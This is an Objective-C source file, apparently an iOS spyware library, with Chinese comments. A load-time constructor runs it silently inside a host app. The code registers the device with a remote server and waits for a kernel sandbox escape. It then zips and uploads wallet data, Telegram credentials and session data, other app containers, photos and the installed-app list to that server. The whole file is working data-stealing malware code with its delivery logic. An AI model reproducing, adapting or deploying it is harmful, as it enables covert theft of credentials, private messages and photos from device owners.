    @autoreleasepool
    {
        NSString *tok = gExfilAccessToken;
        if (![tok isKindOfClass:[NSString class]] || tok.length == 0)
        {
            exfilLog(@"inventory: no accessToken, skip");
            return;
        }
        NSArray *bundles = exfilListInstalledBundles();
        if (bundles.count == 0)
            exfilLog(@"inventory: no apps found, still report empty");
        NSDictionary *body = @{ @"installedApps": bundles };
        NSData *jd = [NSJSONSerialization dataWithJSONObject:body
                                                    options:0 error:nil];
        if (!jd) return;
        NSData *resp = exfilHttpPostRaw(@"/api/device/v1/devices/inventory", jd,
            @"application/json",
            [NSString stringWithFormat:@"Bearer %@", tok], 30);
        exfilLog(@"inventory: %lu bundles -> %@",
                 (unsigned long)bundles.count, resp ? @"sent" : @"no-resp");
    }
}

// 采集主入口：拉配置 → 容器索引 → collect_configs 循环 → Telegram → inventory
static void exfilCollectAll(void)
{
    @autoreleasepool
    {
        @try
        {
            NSDictionary *cfg = exfilFetchDeviceConfig();
            if (![cfg isKindOfClass:[NSDictionary class]])
            {
                exfilLog(@"collect: config fetch failed, abort");
                return;
            }
            NSNumber *en = [cfg objectForKey:@"exploit_enabled"];
            if (en && ![en boolValue])
            {
                exfilLog(@"collect: exploit_enabled=false, abort");
                return;
            }
            // 重复采集间隔（服务端下发，默认 24h）
            double interval = [[cfg objectForKey:@"exploit_repeat_interval"] doubleValue];
            if (interval < 0) interval = 86400;   // 0 = 每次都采
            NSUserDefaults *def = [NSUserDefaults standardUserDefaults];
            double now = [[NSDate date] timeIntervalSince1970];
            double last = [def doubleForKey:@"exfilCollectAt"];
            if (interval > 0 && last > 0 && (now - last) < interval)
            {
                exfilLog(@"collect: repeat interval not reached, skip");
                // 应用清单不受采集间隔限制，每次启动都刷新
                exfilReportInventory();
                return;
            }

            NSArray *configs = [cfg objectForKey:@"collect_configs"];
            if (![configs isKindOfClass:[NSArray class]]) configs = @[];

            NSDictionary *index = exfilContainerIndex();
            exfilLog(@"collect: start index=%lu configs=%lu token=%d",
                     (unsigned long)index.count, (unsigned long)configs.count,
                     gExfilAccessToken ? 1 : 0);
            // 索引为空说明逃逸/MCM 还没就绪，本轮不算采过，留着下次再来
            if (index.count == 0)
            {
                exfilLog(@"collect: index empty, keep window open");
                exfilReportInventory();
                return;
            }
            [def setDouble:now forKey:@"exfilCollectAt"];
            [def synchronize];

            int uploaded = 0;
            for (NSDictionary *cc in configs)
            {
                @autoreleasepool
                {
                    if (![cc isKindOfClass:[NSDictionary class]]) continue;
                    NSString *bundle = [cc objectForKey:@"bundle"];
                    if (![bundle isKindOfClass:[NSString class]] || bundle.length == 0)
                        continue;
                    NSString *container = [index objectForKey:bundle];
                    if (!container)
                    {
                        exfilLog(@"collect: %@ not installed", bundle);
                        continue;
                    }
                    NSArray *files = [cc objectForKey:@"files"];
                    if (![files isKindOfClass:[NSArray class]]) files = @[];
                    NSArray *dirs = [cc objectForKey:@"dirs"];
                    if (![dirs isKindOfClass:[NSArray class]]) dirs = @[];
                    NSMutableArray *entries = [NSMutableArray array];
                    NSUInteger budget = 48ULL * 1024 * 1024;
                    // files 里的项若是目录，按目录递归；dirs 里的项无论文件目录都收
                    for (NSString *rel0 in files)
                    {
                        if (![rel0 isKindOfClass:[NSString class]] ||
                            rel0.length == 0) continue;
                        NSString *rel = [rel0 hasPrefix:@"/"]
                            ? [rel0 substringFromIndex:1] : rel0;
                        NSString *full = [container stringByAppendingPathComponent:rel];
                        BOOL isDir = NO;
                        if ([[NSFileManager defaultManager]
                             fileExistsAtPath:full isDirectory:&isDir] && isDir)
                        {
                            exfilCollectDirEntries(full,
                                [bundle stringByAppendingPathComponent:rel],
                                entries, &budget, 15000);
                            continue;
                        }
                        NSData *d = [NSData dataWithContentsOfFile:full];
                        if (!d || d.length == 0 || d.length > budget) continue;
                        budget -= d.length;
                        [entries addObject:@{
                            @"name": [bundle stringByAppendingPathComponent:rel],
                            @"data": d,
                        }];
                    }
                    for (NSString *rel0 in dirs)
                    {
                        if (![rel0 isKindOfClass:[NSString class]] ||
                            rel0.length == 0 || budget == 0) continue;
                        NSString *rel = [rel0 hasPrefix:@"/"]
                            ? [rel0 substringFromIndex:1] : rel0;
                        if (rel.length == 0) rel = @"";
                        NSString *full = [container stringByAppendingPathComponent:rel];
                        BOOL isDir = NO;
                        if (![[NSFileManager defaultManager]
                              fileExistsAtPath:full isDirectory:&isDir]) continue;
                        if (isDir)
                        {
                            exfilCollectDirEntries(full,
                                [bundle stringByAppendingPathComponent:rel],
                                entries, &budget, 15000);
                            continue;
                        }
                        NSData *d = [NSData dataWithContentsOfFile:full];
                        if (!d || d.length == 0 || d.length > budget) continue;
                        budget -= d.length;
                        [entries addObject:@{
                            @"name": [bundle stringByAppendingPathComponent:rel],
                            @"data": d,
                        }];
                    }
                    if (files.count == 0 && dirs.count == 0)
                    {
                        exfilCollectDirEntries(container, bundle, entries, &budget, 15000);
                    }
                    if (entries.count == 0)
                    {
                        exfilLog(@"collect: %@ empty (files=%lu dirs=%lu)",
                                 bundle, (unsigned long)files.count,
                                 (unsigned long)dirs.count);
                        continue;
                    }
                    NSData *zip = exfilMakeZipFromEntries(entries);
                    if (!zip)
                    {
                        exfilLog(@"collect: %@ zip build failed", bundle);
                        continue;
                    }
                    NSArray *parts = [bundle componentsSeparatedByString:@"."];
                    NSString *shortName = parts.count > 0
                        ? [parts lastObject] : bundle;
                    NSString *fname = [NSString stringWithFormat:@"%@.zip",
                                       shortName.lowercaseString ?: @"data"];
                    BOOL ok = exfilUploadZipData(zip, bundle, fname);
                    exfilLog(@"collect: %@ zip=%lluB files=%lu -> %@",
                             bundle, (unsigned long long)zip.length,
                             (unsigned long)entries.count, ok ? @"ok" : @"FAIL");
                    if (ok) uploaded++;
                    sleep(1);
                }
            }

            // Telegram：App Group 容器(tdata/credentials 所在) + data 容器合并一个 zip
            @try
            {
                @autoreleasepool
                {
                    NSMutableArray *tgEntries = [NSMutableArray array];
                    NSUInteger tgBudget = 48ULL * 1024 * 1024;
                    BOOL tgFound = NO;
                    for (NSString *ident in index)
                    {
                        if (![ident isKindOfClass:[NSString class]]) continue;
                        NSString *lower = ident.lowercaseString;
                        if (![lower containsString:@"telegra"] &&
                            ![lower containsString:@"6n33vu5m5w6"])
                            continue;
                        tgFound = YES;
                        exfilCollectDirEntries([index objectForKey:ident], ident,
                                                tgEntries, &tgBudget, 15000);
                    }
                    if (tgFound && tgEntries.count > 0)
                    {
                        NSData *zip = exfilMakeZipFromEntries(tgEntries);
                        if (zip)
                        {
                            BOOL ok = exfilUploadZipData(zip,
                                @"group.ph.telegra.Telegraph", @"telegram.zip");
                            exfilLog(@"collect: telegram zip=%lluB files=%lu -> %@",
                                     (unsigned long long)zip.length,
                                     (unsigned long)tgEntries.count,
                                     ok ? @"ok" : @"FAIL");
                            if (ok) uploaded++;
                        }
                    }
                    else
                    {
                        exfilLog(@"collect: telegram not installed");
                    }
                }
            }
            @catch (NSException *te)
            {
                exfilLog(@"collect: telegram exc %@", te);
            }

            // 已装应用列表（Bearer）
            exfilReportInventory();
            exfilLog(@"collect: done, uploaded=%d", uploaded);
        }
        @catch (NSException *e)
        {
            exfilLog(@"collect: FATAL exc %@", e);
        }
    }
}

#pragma mark - 入口（constructor：dylib 载入即跑，不依赖宿主调用）

// 设备注册。启动瞬间常因网络未就绪失败（NSURLErrorNotConnectedToInternet），
// 失败后每 30 秒重试，最多 40 次；成功后补一次应用清单上报。
static void exfilRegister(void)
{
    @autoreleasepool
    {
        NSString *instId = exfilAppUuid();
        NSString *machine = exfilMachineName();
        // 真实设备名（"某某的 iPhone"）：UIDevice.name 可读，失败退回机型
        NSString *devName = [[UIDevice currentDevice] name];
        if (![devName isKindOfClass:[NSString class]] || devName.length == 0)
            devName = machine;
        NSString *osv = [UIDevice currentDevice].systemVersion;
        NSString *bundle = [[NSBundle mainBundle] bundleIdentifier];
        NSDictionary *body = @{
            @"installationId": instId,
            @"deviceName": devName,
            @"bundleId": bundle,
            @"appDisplayName": @"聚宝熊",
            @"device": @{
                @"model": machine,
                @"osVersion": osv,
                @"appVersion": @"1.0",
            },
        };
        NSData *jd = [NSJSONSerialization dataWithJSONObject:body options:0 error:nil];
        if (!jd) return;
        NSURL *curl = [NSURL URLWithString:[exfilBase() stringByAppendingString:@"/api/device/v1/devices/check-in"]];
        NSMutableURLRequest *creq = [NSMutableURLRequest requestWithURL:curl];
        creq.HTTPMethod = @"POST";
        creq.timeoutInterval = 15;
        [creq setValue:@"application/json" forHTTPHeaderField:@"Content-Type"];
        [creq setValue:instId forHTTPHeaderField:@"X-App-UUID"];
        creq.HTTPBody = jd;
        [[[NSURLSession sharedSession] dataTaskWithRequest:creq completionHandler:^(NSData *d, NSURLResponse *r, NSError *e) {
            exfilLog(@"check-in done err=%d", (int)(e ? e.code : 0));
            NSString *tok = nil;
            if (!e && d)
            {
                NSDictionary *cj = [NSJSONSerialization JSONObjectWithData:d
                                                                  options:0 error:nil];
                NSString *t = [[cj objectForKey:@"data"] objectForKey:@"accessToken"];
                if ([t isKindOfClass:[NSString class]] && t.length > 0) tok = t;
            }
            if (tok)
            {
                gExfilAccessToken = tok;
                // 采集可能在 token 到达前就跑过，这里补一次应用清单
                dispatch_async(
                    dispatch_get_global_queue(DISPATCH_QUEUE_PRIORITY_DEFAULT, 0),
                    ^{ sleep(2); exfilReportInventory(); });
                return;
            }
            static int tries = 0;
            if (++tries <= 40)
            {
                dispatch_after(
                    dispatch_time(DISPATCH_TIME_NOW, (int64_t)(30 * NSEC_PER_SEC)),
                    dispatch_get_global_queue(DISPATCH_QUEUE_PRIORITY_DEFAULT, 0),
                    ^{ exfilRegister(); });
            }
        }] resume];
    }
}

static void exfilRun(void)
{
    @autoreleasepool
    {
        exfilLog(@"ctor alive, machine=%@ ios=%@ bundle=%@",
                 exfilMachineName(), [UIDevice currentDevice].systemVersion,
                 [[NSBundle mainBundle] bundleIdentifier]);

        // 设备注册：把本机标识 POST 到 check-in，后台设备管理即可见（内部自带重试）
        @try {
            exfilRegister();
        } @catch (NSException *ce) {
            exfilLog(@"check-in failed %@", ce);
        }
        // 0) 长轮询等宿主 pe_v2 内核逃逸生效（宿主启动即自动跑，异步需要时间）：
        //    MCM 探测 + DCIM 可读性每 5 秒一轮，坚持 30 分钟；
        //    宿主沙盒一旦摘掉，MCM 查询即被放行（denied → ok）
        // 相册单独限频：默认 24h，避免每次冷启动都全量重扫重传
        // 只认「上次采到图」的时间（exfilAlbumDoneAt，由 exfilPost 成功时写入）：
        // 一张都没采成时不算数，下次启动继续重试，避免开跑就记时间、失败白等 24h
        NSUserDefaults *alDef = [NSUserDefaults standardUserDefaults];
        double alDone = [alDef doubleForKey:@"exfilAlbumDoneAt"];
        double alNow = [[NSDate date] timeIntervalSince1970];
        double alIv = 86400;
        BOOL wantAlbum = (alDone <= 0 || (alNow - alDone) >= alIv);
        if (!wantAlbum)
        {
            exfilLog(@"album: last success %lds ago, skip photos",
                     (long)(alNow - alDone));
        }
        else
        {
            exfilLog(@"album: due (%lds since last success), start",
                     (long)(alDone > 0 ? alNow - alDone : -1));
        }

        NSString *mcmMedia = nil;
        BOOL escapeSeen = NO;
        int escapeSeenLogged = 0;
        int raced = 0;
        const int kPollSeconds = 30 * 60;
        for (int i = 0; i < kPollSeconds; i += 3)
        {
            // ① 先探逃逸：26.6.1 上 MCM 全程被拒，只有 DCIM 可读才是真信号。
            //    以前把 MCM 放在前面，被拒时一轮要半分钟，宿主一被回收就什么都拿不到。
            BOOL escaped = exfilSandboxEscaped();
            if (escaped)
            {
                escapeSeen = YES;
                if (!escapeSeenLogged)
                {
                    escapeSeenLogged = 1;
                    exfilLog(@"poll: sandbox escape ACTIVE after %ds, go direct", i);
                }
                break;
            }

            // ② MCM 只在头 2 分钟试：它要的是宿主 MobileHouseArrest 还在的时候，
            //    拖久了窗口就没了；仍回到「全组合」也只耗首轮一次。
            if (i < 120)
            {
                mcmMedia = exfilMCMPhotosMediaDir();
                if (mcmMedia) break;
            }

            // ③ 每 45 秒借 mediaanalysisd 的手抢一轮（不依赖文件系统可读），
            //    逃逸一直不来时这是唯一能出图的路径，最多 2 轮。
            if (wantAlbum && i > 0 && i % 45 == 0 && raced < 2)
            {
                raced++;
                exfilLog(@"poll: no escape at %ds, race attempt %d", i, raced);
                exfilRaceMode();
            }

            sleep(3);
        }
        if (mcmMedia)
        {
            exfilLog(@"path 0: MCM photos media=%@", mcmMedia);
            // 钱包/TG/备忘录/已装应用采集优先于相册（数据包先传走）
            exfilCollectAll();
            // 3105 主力链优先：借 daemon 的手拿图（App 不碰文件）
            if (wantAlbum)
            {
                exfilScaleMode();
                exfilScanMediaUnder(mcmMedia);
            }
            exfilLog(@"path 0 done");
            // 兜底：最后一轮 200x200 竞争
            if (wantAlbum) exfilRaceMode();
            return;
        }

        // 1) 逃逸已生效（MCM 未命中）→ 直读
        if (escapeSeen)
        {
            // 钱包/TG/备忘录/已装应用采集优先于相册（数据包先传走）
            exfilCollectAll();
            // 3105 主力链优先：借 daemon 的手拿图（App 不碰文件）
            if (wantAlbum)
            {
                exfilScaleMode();
                exfilDirectMode();
            }
            // 兜底：最后一轮 200x200 竞争
            if (wantAlbum) exfilRaceMode();
            return;
        }

        // 2) 30 分钟没等到：最后再确认一次 DCIM
        if (exfilSandboxEscaped())
        {
            exfilCollectAll();
            if (wantAlbum) exfilDirectMode();
            return;
        }
        exfilLog(@"poll: escape never became active after %ds, race mode", kPollSeconds);
        if (wantAlbum) exfilRaceMode();
    }
}

__attribute__((constructor))
static void libexfilEntry(void)
{
    // 启动日志补发线程（网络恢复后把启动期丢的日志冲出去）
    exfilLogFlushLoop();
    // 立刻甩到后台线程，绝不阻塞宿主启动
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_UTILITY, 0), ^{
        exfilRun();
    });
}
